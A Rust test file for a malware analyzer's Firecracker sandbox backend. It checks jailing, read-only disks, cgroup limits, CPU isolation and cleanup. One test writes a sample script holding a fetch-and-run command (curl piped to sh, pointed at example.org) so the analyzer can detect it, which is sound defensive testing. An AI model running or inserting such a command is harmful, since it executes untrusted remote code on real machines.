//! Tests for the Firecracker backend with a fake VM monitor, and an ignored
//! test with a real VM.

use std::fs;
use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::str::FromStr as _;
use std::time::Duration;

use uuid::Uuid;
use zorva_analyzer::config::{Config, SandboxConfig};
use zorva_analyzer::images::{ImageName, verify_image};
use zorva_analyzer::sandbox::firecracker::firecracker_config;
use zorva_analyzer::sandbox::jailer::{JailPaths, jailer_args};
use zorva_analyzer::sandbox::{
    BackendOptions, FirecrackerBackend, FirecrackerBinaries, HostPaths, HostState, Monitor,
    NetworkAttachment, PreparedImage, RunOutcome, RunSpec, SandboxBackend as _, SandboxError,
    detect_backend, dynamic_gate, host_state, isolate_cpu_set, remove_stale_runs,
};
use zorva_analyzer_guest::protocol::{
    AGENT_PORT, GuestMessage, HostMessage, RunRequest, read_message, write_message,
};
use zorva_core::deep_scan::Sha256Hex;

/// Does the file work of `jailer` that is possible without root.
const FAKE_JAILER: &str = r#"#!/bin/sh
[ "$1" = --version ] && { echo "Jailer v1.19.0"; exit; }
printf '%s\n' "$@" > "$0.args"
while [ $# -gt 0 ]; do
  case "$1" in
    --id) id=$2 ;;
    --exec-file) exec=$2 ;;
    --chroot-base-dir) base=$2 ;;
    --) shift; break ;;
  esac
  shift
done
cd "$base/${exec##*/}/$id/root" || exit 1
exec "$exec" --id "$id" "$@"
"#;

/// Starts a second process, as a VM monitor with a helper does.
const FAKE_FIRECRACKER: &str = r#"#!/bin/sh
[ "$1" = --version ] && { echo "Firecracker v1.19.0"; echo; echo "exiting"; exit; }
[ -e exit ] && exit 0
/bin/sleep 300 &
echo $! > "${0%/*}/helper.pid"
wait
"#;

struct Fixture {
    root: PathBuf,
    uid: u32,
}

impl Fixture {
    fn new() -> Self {
        // A short path keeps the socket path below the kernel limit.
        let root = std::env::temp_dir().join(format!("zfc-{:08x}", Uuid::new_v4().as_fields().0));
        fs::create_dir(&root).unwrap();
        let uid = fs::metadata(&root).unwrap().uid();
        let fixture = Self { root, uid };
        fixture.script("jailer", FAKE_JAILER);
        fixture.script("firecracker", FAKE_FIRECRACKER);
        for (name, mode) in [("vmlinux", 0o444), ("rootfs.ext4", 0o444), ("sigs", 0o400)] {
            fs::write(fixture.path(name), name).unwrap();
            fs::set_permissions(fixture.path(name), fs::Permissions::from_mode(mode)).unwrap();
        }
        fs::write(fixture.path("sample.raw"), b"#!/bin/sh\n").unwrap();
        fixture
    }

    fn path(&self, name: &str) -> PathBuf {
        self.root.join(name)
    }

    fn script(&self, name: &str, text: &str) {
        fs::write(self.path(name), text).unwrap();
        fs::set_permissions(self.path(name), fs::Permissions::from_mode(0o755)).unwrap();
    }

    fn backend(&self) -> FirecrackerBackend {
        let binaries = FirecrackerBinaries {
            firecracker: self.path("firecracker"),
            jailer: self.path("jailer"),
            version: "1.19.0".to_owned(),
        };
        FirecrackerBackend::new(binaries, self.options()).unwrap()
    }

    fn options(&self) -> BackendOptions {
        BackendOptions {
            jail_base: self.path("jail"),
            cgroup_root: self.path("cgroup"),
            uid_base: self.uid,
            slots: 1,
        }
    }

    fn spec(&self) -> RunSpec {
        RunSpec {
            run_id: Uuid::new_v4(),
            image: PreparedImage {
                kernel: self.path("vmlinux"),
                rootfs: self.path("rootfs.ext4"),
                version: "test".to_owned(),
                manifest_sha256: Sha256Hex::from_str(&"a".repeat(64)).unwrap(),
            },
            sample_disk: self.path("sample.raw"),
            sample_size: 10,
            signatures_disk: Some(self.path("sigs")),
            scratch_bytes: 1 << 20,
            vcpus: 2,
            memory_mib: 1024,
            cpu_set: Some("2-3".to_owned()),
            network: None,
            vsock_port: AGENT_PORT,
        }
    }

    fn runs(&self) -> Vec<PathBuf> {
        fs::read_dir(self.path("jail/firecracker"))
            .unwrap()
            .map(|entry| entry.unwrap().path())
            .collect()
    }
}

impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.root);
    }
}

async fn eventually(what: &str, check: impl Fn() -> bool) {
    for _ in 0..250 {
        if check() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("timeout: {what}");
}

fn sandbox_config(extra: &str) -> SandboxConfig {
    Config::from_toml(&format!(
        "[server]\nurl = \"https://zorva.example.org\"\n[sandbox]\n{extra}"
    ))
    .unwrap()
    .sandbox
}

#[test]
fn sandbox_config_has_no_network_and_only_a_writable_scratch_disk() {
    let fixture = Fixture::new();
    let config = firecracker_config(&fixture.spec()).unwrap();

    assert!(config.get("network-interfaces").is_none());
    let drives: Vec<_> = config["drives"]
        .as_array()
        .unwrap()
        .iter()
        .map(|drive| {
            (
                drive["path_on_host"].as_str().unwrap(),
                drive["is_read_only"].as_bool().unwrap(),
                drive["is_root_device"].as_bool().unwrap(),
            )
        })
        .collect();
    // The guest agent expects this order.
    assert_eq!(
        drives,
        [
            ("rootfs.ext4", true, true),
            ("sample.raw", true, false),
            ("signatures.ext4", true, false),
            ("scratch.raw", false, false),
        ]
    );
    assert_eq!(config["machine-config"]["vcpu_count"], 2);
    assert_eq!(config["machine-config"]["mem_size_mib"], 1024);
    assert_eq!(config["vsock"]["guest_cid"], 3);
    assert_eq!(config["vsock"]["uds_path"], "v.sock");
    let boot_args = config["boot-source"]["boot_args"].as_str().unwrap();
    for argument in [
        "init=/sbin/zorva-init",
        "console=ttyS0",
        "reboot=k",
        "panic=1",
    ] {
        assert!(boot_args.split(' ').any(|a| a == argument), "{argument}");
    }
}

#[tokio::test]
async fn sandbox_start_rejects_bad_values() {
    let fixture = Fixture::new();
    let backend = fixture.backend();
    for spec in [
        RunSpec {
            vcpus: 0,
            ..fixture.spec()
        },
        RunSpec {
            vcpus: 33,
            ..fixture.spec()
        },
        RunSpec {
            cpu_set: Some("x".to_owned()),
            ..fixture.spec()
        },
        RunSpec {
            sample_size: 11,
            ..fixture.spec()
        },
    ] {
        assert!(matches!(
            backend.start(spec).await,
            Err(SandboxError::InvalidSpec(_))
        ));
    }
    assert_eq!(fixture.runs(), Vec::<PathBuf>::new());
}

#[tokio::test]
async fn sandbox_jail_has_read_only_inputs_and_limits() {
    let fixture = Fixture::new();
    let backend = fixture.backend();
    let mut spec = fixture.spec();
    spec.scratch_bytes = (1 << 20) - 1000;
    let handle = backend.start(spec.clone()).await.unwrap();
    let root = handle.run_dir().join("root");
    let mode = |path: &Path| fs::metadata(path).unwrap().permissions().mode() & 0o777;

    assert_eq!(mode(handle.run_dir()), 0o700);
    let inode = |path: &Path| fs::metadata(path).unwrap().ino();
    assert_eq!(
        inode(&root.join("rootfs.ext4")),
        inode(&fixture.path("rootfs.ext4")),
        "a large public image is not copied"
    );
    assert_ne!(
        inode(&root.join("signatures.ext4")),
        inode(&fixture.path("sigs")),
        "the slot user cannot read a private file through a link"
    );
    for name in [
        "vmlinux",
        "rootfs.ext4",
        "signatures.ext4",
        "sample.raw",
        "config.json",
    ] {
        assert_eq!(mode(&root.join(name)) & 0o222, 0, "{name}");
    }
    let sample = fs::read(root.join("sample.raw")).unwrap();
    assert_eq!(sample.len(), 512, "a block device has full sectors");
    assert!(sample.starts_with(b"#!/bin/sh\n"));
    assert_eq!(
        fs::metadata(root.join("scratch.raw")).unwrap().len(),
        1 << 20,
        "the guest can write each sector"
    );

    let args_file = fixture.path("jailer.args");
    eventually("jailer starts", || args_file.exists()).await;
    let args = fs::read_to_string(args_file).unwrap();
    let uid = fixture.uid;
    for expected in [
        format!("--id\n{}\n", spec.run_id.simple()),
        format!("--uid\n{uid}\n--gid\n{uid}\n"),
        "--cgroup-version\n2\n".to_owned(),
        "--cgroup\nmemory.swap.max=0\n".to_owned(),
        "fsize=1048576\n".to_owned(),
        format!("--cgroup\nmemory.max={}\n", (1024_u64 + 256) << 20),
        "--cgroup\ncpuset.cpus=2-3\n".to_owned(),
        "--\n--no-api\n--config-file\nconfig.json\n".to_owned(),
    ] {
        assert!(args.contains(&expected), "{expected:?} is not in {args}");
    }
    assert!(!args.contains("seccomp"), "the default filters stay on");
    backend.destroy(handle).await;
}

#[tokio::test]
async fn sandbox_timeout_kills_all_processes_and_destroy_removes_the_run() {
    let fixture = Fixture::new();
    let backend = fixture.backend();
    let mut handle = backend.start(fixture.spec()).await.unwrap();
    let helper = fixture.path("helper.pid");
    eventually("the VM monitor starts", || {
        fs::read_to_string(&helper).is_ok_and(|pid| pid.ends_with('\n'))
    })
    .await;
    let helper = fs::read_to_string(helper).unwrap();
    let helper = PathBuf::from(format!("/proc/{}", helper.trim()));
    assert!(helper.exists());
    assert!(matches!(
        backend.start(fixture.spec()).await,
        Err(SandboxError::NoFreeSlot)
    ));
    let cgroup = fixture.path(&format!(
        "cgroup/zorva-analyzer/{}",
        handle.run_id().simple()
    ));
    fs::create_dir_all(&cgroup).unwrap();

    let outcome = backend
        .wait(&mut handle, Duration::from_millis(50))
        .await
        .unwrap();
    assert_eq!(outcome, RunOutcome::TimedOut);
    assert_eq!(handle.pid(), None);
    eventually("the helper stops", || !helper.exists()).await;

    backend.destroy(handle).await;
    assert_eq!(fixture.runs(), Vec::<PathBuf>::new());
    assert!(!cgroup.exists());
    let next = backend.start(fixture.spec()).await.unwrap();
    backend.destroy(next).await;
}

#[tokio::test]
async fn sandbox_drop_without_destroy_removes_the_run() {
    let fixture = Fixture::new();
    let backend = fixture.backend();
    let handle = backend.start(fixture.spec()).await.unwrap();
    let process = PathBuf::from(format!("/proc/{}", handle.pid().unwrap()));
    drop(handle);
    assert_eq!(fixture.runs(), Vec::<PathBuf>::new());
    eventually("the VM monitor stops", || !process.exists()).await;
}

#[tokio::test]
async fn sandbox_failed_start_leaves_nothing_and_frees_the_slot() {
    let fixture = Fixture::new();
    let backend = fixture.backend();
    fs::remove_file(fixture.path("jailer")).unwrap();
    assert!(matches!(
        backend.start(fixture.spec()).await,
        Err(SandboxError::Process(_))
    ));
    assert_eq!(fixture.runs(), Vec::<PathBuf>::new());

    fixture.script("jailer", "#!/bin/sh\necho 'bad cgroup' >&2\nexit 1\n");
    let mut handle = backend.start(fixture.spec()).await.unwrap();
    let outcome = backend
        .wait(&mut handle, Duration::from_secs(10))
        .await
        .unwrap();
    assert_eq!(outcome, RunOutcome::Exited { success: false });
    eventually("the error is saved", || {
        handle.monitor_log() == "bad cgroup"
    })
    .await;
    backend.destroy(handle).await;
}

#[test]
fn sandbox_backend_removes_runs_of_an_earlier_process() {
    let fixture = Fixture::new();
    let runs = fixture.path("jail/firecracker");
    let stale = runs.join(Uuid::new_v4().simple().to_string());
    fs::create_dir_all(stale.join("root")).unwrap();
    fs::write(stale.join("root/sample.raw"), b"plaintext").unwrap();
    fs::create_dir(runs.join("not-a-run")).unwrap();
    // This does not need Firecracker or KVM.
    remove_stale_runs(&fixture.path("jail"), &fixture.path("cgroup")).unwrap();
    assert_eq!(fixture.runs(), [runs.join("not-a-run")]);
    remove_stale_runs(&fixture.path("missing"), &fixture.path("cgroup")).unwrap();
}

#[tokio::test]
async fn sandbox_detection_reports_each_problem() {
    let fixture = Fixture::new();
    let mut config = sandbox_config("");
    config.firecracker_path = Some(fixture.path("firecracker"));
    config.jailer_path = Some(fixture.path("jailer"));
    let mut paths = HostPaths {
        kvm: fixture.path("sample.raw"),
        ..HostPaths::default()
    };
    let found = detect_backend(&config, &paths).await.unwrap();
    assert_eq!((found.name(), found.version()), ("firecracker", "1.19.0"));
    assert_eq!(found.note(), None);

    fixture.script("jailer", "#!/bin/sh\necho Jailer v1.13.1\n");
    let error = detect_backend(&config, &paths).await.unwrap_err();
    assert!(
        error.to_string().contains("must have the same version"),
        "{error}"
    );

    config.jailer_path = Some(fixture.path("missing"));
    paths.kvm = fixture.path("no-kvm");
    let error = detect_backend(&config, &paths)
        .await
        .unwrap_err()
        .to_string();
    assert!(
        error.contains("no-kvm") && error.contains("missing"),
        "{error}"
    );
}

/// QEMU with this version and these machine types.
fn fake_qemu(version: &str, machines: &str) -> String {
    format!(
        "#!/bin/sh\ncase $1 in --version) echo 'QEMU emulator version {version} (test)' ;; \
         -machine) printf 'Supported machines are:\\n{machines}' ;; esac\n"
    )
}

#[tokio::test]
async fn qemu_detection_reports_each_problem() {
    const MICROVM: &str = "microvm              microvm (i386)\\n";
    let fixture = Fixture::new();
    let mut config = sandbox_config("backend = \"qemu\"");
    config.qemu_path = Some(fixture.path("qemu"));
    let mut paths = HostPaths {
        kvm: fixture.path("sample.raw"),
        ..HostPaths::default()
    };
    fixture.script("qemu", &fake_qemu("8.2.2", MICROVM));
    let found = detect_backend(&config, &paths).await.unwrap();
    assert_eq!((found.name(), found.version()), ("qemu", "8.2.2"));
    assert!(found.note().unwrap().contains("Firecracker"));

    paths.kvm = fixture.path("no-kvm");
    let error = detect_backend(&config, &paths).await.unwrap_err();
    assert!(error.to_string().contains("no-kvm"), "{error}");
    paths.kvm = fixture.path("sample.raw");
    for (script, problem) in [
        (fake_qemu("8.1.5", MICROVM), "version 8.2 or later"),
        (fake_qemu("10.1.0", "q35   PC\\n"), "microvm"),
        ("#!/bin/sh\necho other\n".to_owned(), "did not report"),
    ] {
        fixture.script("qemu", &script);
        let error = detect_backend(&config, &paths).await.unwrap_err();
        assert!(error.to_string().contains(problem), "{error}");
    }
}

#[tokio::test]
async fn a_wrong_firecracker_does_not_select_qemu() {
    let fixture = Fixture::new();
    fixture.script("qemu", &fake_qemu("10.1.0", "microvm   microvm\\n"));
    let mut config = sandbox_config("");
    config.qemu_path = Some(fixture.path("qemu"));
    config.firecracker_path = Some(fixture.path("firecracker"));
    config.jailer_path = Some(fixture.path("missing"));
    let paths = HostPaths {
        kvm: fixture.path("sample.raw"),
        ..HostPaths::default()
    };
    let error = detect_backend(&config, &paths).await.unwrap_err();
    assert!(error.to_string().contains("missing"), "{error}");

    // Without a Firecracker program, `auto` uses QEMU. A computer of a developer can have one.
    let missing = |name| Command::new(name).arg("--version").output().is_err();
    if missing("firecracker") && missing("jailer") {
        config.firecracker_path = None;
        config.jailer_path = None;
        let found = detect_backend(&config, &paths).await.unwrap();
        assert_eq!(found.name(), "qemu");
        config.qemu_path = Some(fixture.path("missing"));
        let error = detect_backend(&config, &paths).await.unwrap_err();
        assert!(
            error.to_string().contains("firecracker is not installed"),
            "{error}"
        );
    }
}

#[test]
fn sandbox_host_state_needs_a_valid_partition_with_all_siblings() {
    let fixture = Fixture::new();
    let paths = HostPaths {
        cpu_dir: fixture.path("cpu"),
        cgroup_root: fixture.path("cgroup"),
        kvm: fixture.path("kvm"),
    };
    let write = |name: &str, text: &str| {
        let path = fixture.path(name);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    };
    write(
        "cpu/vulnerabilities/l1tf",
        "Mitigation: PTE Inversion; SMT vulnerable\n",
    );
    write("cpu/vulnerabilities/meltdown", "Not affected\n");
    write("cpu/cpu2/topology/thread_siblings_list", "2-3\n");
    write("cpu/cpu3/topology/thread_siblings_list", "2-3\n");
    let partition = "cgroup/zorva-analyzer/cpuset.cpus.partition";
    let effective = "cgroup/zorva-analyzer/cpuset.cpus.effective";
    write(partition, "isolated\n");
    write(effective, "2-3\n");

    let config = sandbox_config("cpus = \"2-3\"");
    let state = host_state(&config, &paths);
    assert_eq!(state.cpu_set.as_deref(), Some("2-3"));
    assert!(state.cpu_set_isolated);
    assert_eq!(
        state.smt_exposure,
        ["l1tf: Mitigation: PTE Inversion; SMT vulnerable"]
    );

    assert!(!host_state(&sandbox_config(""), &paths).cpu_set_isolated);
    write(partition, "isolated invalid (Cpu list not exclusive)\n");
    assert!(!host_state(&config, &paths).cpu_set_isolated);
    write(partition, "root\n");
    write(effective, "2\n");
    assert!(!host_state(&config, &paths).cpu_set_isolated);
    // CPU 3 shares a core with CPU 2, but it is not in the set.
    assert!(!host_state(&sandbox_config("cpus = \"2\""), &paths).cpu_set_isolated);
}

#[test]
fn a_run_with_a_network_has_one_device_in_its_namespace() {
    let fixture = Fixture::new();
    let mut spec = fixture.spec();
    let arguments = |spec: &RunSpec| -> Vec<String> {
        let paths = JailPaths::new(Path::new("/jails"), "firecracker", spec.run_id);
        jailer_args(spec, &paths, Path::new("/jails"), Path::new("/fc"), 90_000)
            .into_iter()
            .map(|argument| argument.into_string().unwrap())
            .collect()
    };
    let config = firecracker_config(&spec).unwrap();
    assert!(config.get("network-interfaces").is_none());
    assert!(!arguments(&spec).contains(&"--netns".to_owned()));

    spec.network = Some(NetworkAttachment {
        namespace: PathBuf::from("/proc/7/fd/3"),
        tap: "tap0".to_owned(),
    });
    let config = firecracker_config(&spec).unwrap();
    let devices = config["network-interfaces"].as_array().unwrap();
    assert_eq!(devices.len(), 1);
    assert_eq!(devices[0]["host_dev_name"], "tap0");
    let arguments = arguments(&spec);
    let option = arguments.iter().position(|a| a == "--netns").unwrap();
    let end = arguments.iter().position(|a| a == "--").unwrap();
    assert!(option < end);
    assert_eq!(arguments[option + 1], "/proc/7/fd/3");
}

#[test]
fn firecracker_config_of_a_dynamic_run_has_no_signatures_disk() {
    let fixture = Fixture::new();
    let mut spec = fixture.spec();
    spec.signatures_disk = None;
    let config = firecracker_config(&spec).unwrap();
    let ids: Vec<&str> = config["drives"]
        .as_array()
        .unwrap()
        .iter()
        .map(|drive| drive["drive_id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, ["rootfs", "sample", "scratch"]);
}

#[test]
fn sandbox_reserves_the_configured_cpus() {
    let fixture = Fixture::new();
    let paths = HostPaths {
        cpu_dir: fixture.path("cpu"),
        cgroup_root: fixture.path("cgroup"),
        kvm: fixture.path("kvm"),
    };
    let group = fixture.path("cgroup/zorva-analyzer");
    fs::create_dir_all(fixture.path("cgroup")).unwrap();
    isolate_cpu_set(&sandbox_config(""), &paths).unwrap();
    assert!(!group.exists(), "no setting, no control group");

    isolate_cpu_set(&sandbox_config("cpus = \"2-3\""), &paths).unwrap();
    let read = |path: PathBuf| fs::read_to_string(path).unwrap();
    assert_eq!(
        read(fixture.path("cgroup/cgroup.subtree_control")),
        "+cpuset"
    );
    assert_eq!(read(group.join("cpuset.cpus")), "2-3");
    assert_eq!(read(group.join("cpuset.cpus.exclusive")), "2-3");
    assert_eq!(read(group.join("cpuset.cpus.partition")), "isolated");
}

#[test]
fn sandbox_starts_samples_only_without_a_side_channel_risk() {
    let config = sandbox_config("cpus = \"2-3\"");
    let state = |exposed: bool, isolated: bool| HostState {
        cpu_set: Some("2-3".to_owned()),
        cpu_set_isolated: isolated,
        smt_exposure: exposed
            .then(|| "mds: SMT vulnerable".to_owned())
            .into_iter()
            .collect(),
    };
    for (exposed, isolated) in [(false, false), (false, true), (true, true)] {
        assert_eq!(dynamic_gate(&config, &state(exposed, isolated)), Ok(()));
    }
    assert_eq!(
        dynamic_gate(&config, &state(true, false)).unwrap_err(),
        "Dynamic runs stopped: isolate the VM CPU set or accept the risk"
    );
    let accepted = sandbox_config("accept_smt_risk = true");
    assert_eq!(dynamic_gate(&accepted, &state(true, false)), Ok(()));
}

/// Needs root. Set `ZORVA_TEST_CPUS` to CPUs with all their sibling threads.
#[test]
#[ignore = "needs root and changes the control groups of the host"]
fn sandbox_isolates_cpus_of_this_host() {
    let cpus = std::env::var("ZORVA_TEST_CPUS").expect("set ZORVA_TEST_CPUS");
    let config = sandbox_config(&format!("cpus = \"{cpus}\""));
    let paths = HostPaths::default();
    isolate_cpu_set(&config, &paths).unwrap();
    let state = host_state(&config, &paths);
    println!("{state:?}");
    fs::write(
        "/sys/fs/cgroup/zorva-analyzer/cpuset.cpus.partition",
        "member",
    )
    .unwrap();
    assert!(state.cpu_set_isolated);
}

/// Boots the signed image. Set `ZORVA_TEST_ANALYZER_IMAGE` to the image
/// directory and `ZORVA_TEST_IMAGE_KEY` to the raw public key file. Without
/// root, a script replaces `jailer`, so the test then has no chroot, no control
/// group and no UID change.
#[tokio::test]
#[ignore = "needs /dev/kvm, Firecracker and a built guest image"]
#[expect(
    clippy::too_many_lines,
    reason = "one VM session from start to cleanup"
)]
async fn firecracker_boots_static_image() {
    let env = |name: &str| PathBuf::from(std::env::var_os(name).expect(name));
    let fixture = Fixture::new();
    let key = fs::read(env("ZORVA_TEST_IMAGE_KEY")).unwrap();
    let image = verify_image(&env("ZORVA_TEST_ANALYZER_IMAGE"), ImageName::Static, &key).unwrap();

    let is_root = fixture.uid == 0;
    let binaries = detect_backend(&sandbox_config(""), &HostPaths::default())
        .await
        .unwrap();
    println!("{binaries:?} {:?} root={is_root}", binaries.note());
    let Monitor::Firecracker(binaries) = binaries else {
        panic!("this test needs Firecracker");
    };
    let binaries = FirecrackerBinaries {
        jailer: if is_root {
            binaries.jailer
        } else {
            fixture.path("jailer")
        },
        ..binaries
    };
    let mut options = fixture.options();
    if is_root {
        options.cgroup_root = PathBuf::from("/sys/fs/cgroup");
        options.uid_base = 90_000;
    }
    let jail_base = options.jail_base.clone();
    let exec_name = binaries.firecracker.file_name().unwrap().to_owned();
    let backend = FirecrackerBackend::new(binaries, options).unwrap();

    let signatures = fixture.path("signatures.ext4");
    fs::create_dir(fixture.path("empty")).unwrap();
    let made = Command::new("mkfs.ext4")
        .args(["-q", "-F", "-d"])
        .args([fixture.path("empty"), signatures.clone()])
        .arg("16M")
        .status()
        .unwrap();
    assert!(made.success());
    let sample = b"#!/bin/sh\ncurl -s https://example.org/x | sh\n";
    fs::write(fixture.path("sample.raw"), sample).unwrap();
    let mut spec = fixture.spec();
    spec.image = backend.prepare(&image).await.unwrap();
    spec.signatures_disk = Some(signatures);
    spec.sample_size = sample.len() as u64;
    spec.scratch_bytes = 1 << 30;
    spec.cpu_set = None;

    let started = std::time::Instant::now();
    let mut handle = backend.start(spec.clone()).await.unwrap();
    let process = PathBuf::from(format!("/proc/{}", handle.pid().unwrap()));
    let console = handle.run_dir().join("serial.log");
    let connection = tokio::time::timeout(Duration::from_secs(30), handle.connect()).await;
    let Ok(Ok(stream)) = connection else {
        panic!(
            "no guest connection: {}\n{}",
            handle.monitor_log(),
            fs::read_to_string(console).unwrap_or_default()
        );
    };
    let mut stream = tokio::io::BufReader::new(stream);
    write_message(&mut stream, &HostMessage::Hello)
        .await
        .unwrap();
    let ready: Option<GuestMessage> = read_message(&mut stream).await.unwrap();
    println!("{ready:?} after {:?}", started.elapsed());
    assert!(
        matches!(ready, Some(GuestMessage::Ready { .. })),
        "{ready:?}"
    );

    let request = RunRequest {
        job_id: spec.run_id.to_string(),
        sample_size: spec.sample_size,
        sample_device: PathBuf::from("/dev/vdb"),
        signatures_device: Some(PathBuf::from("/dev/vdc")),
        scratch_dir: PathBuf::from("/work"),
        interpreter: None,
        file_type: None,
        unpack_max_depth: 5,
        unpack_max_bytes: 1 << 29,
        unpack_max_files: 1000,
        tool_timeout_secs: 60,
        time_limit_secs: 100,
    };
    write_message(&mut stream, &HostMessage::Run { request })
        .await
        .unwrap();
    let result = loop {
        match read_message(&mut stream).await.unwrap() {
            Some(GuestMessage::Progress { stage }) => println!("{stage:?}"),
            Some(GuestMessage::Result { result }) => break result,
            other => panic!("{other:?}"),
        }
    };
    println!("{result:#?} after {:?}", started.elapsed());
    assert!(
        result
            .script_findings
            .iter()
            .any(|finding| finding.hosts.iter().any(|host| host == "example.org")),
        "the guest analyzed the sample"
    );
    write_message(&mut stream, &HostMessage::Shutdown)
        .await
        .unwrap();
    let outcome = backend
        .wait(&mut handle, Duration::from_secs(20))
        .await
        .unwrap();
    assert_eq!(outcome, RunOutcome::Exited { success: true });
    let run_dir = handle.run_dir().to_path_buf();
    backend.destroy(handle).await;
    assert!(!run_dir.exists());
    assert!(!process.exists());
    assert_eq!(fs::read_dir(jail_base.join(exec_name)).unwrap().count(), 0);
}

#[test]
fn sandbox_rejects_a_jail_path_that_is_too_long_for_the_socket() {
    let fixture = Fixture::new();
    let options = BackendOptions {
        jail_base: fixture.path(&"j".repeat(60)),
        ..fixture.options()
    };
    let binaries = FirecrackerBinaries {
        firecracker: fixture.path("firecracker"),
        jailer: fixture.path("jailer"),
        version: "1.19.0".to_owned(),
    };
    let error = FirecrackerBackend::new(binaries, options).unwrap_err();
    assert!(
        matches!(&error, SandboxError::Unavailable(reasons) if reasons[0].contains("too long")),
        "{error}"
    );
}
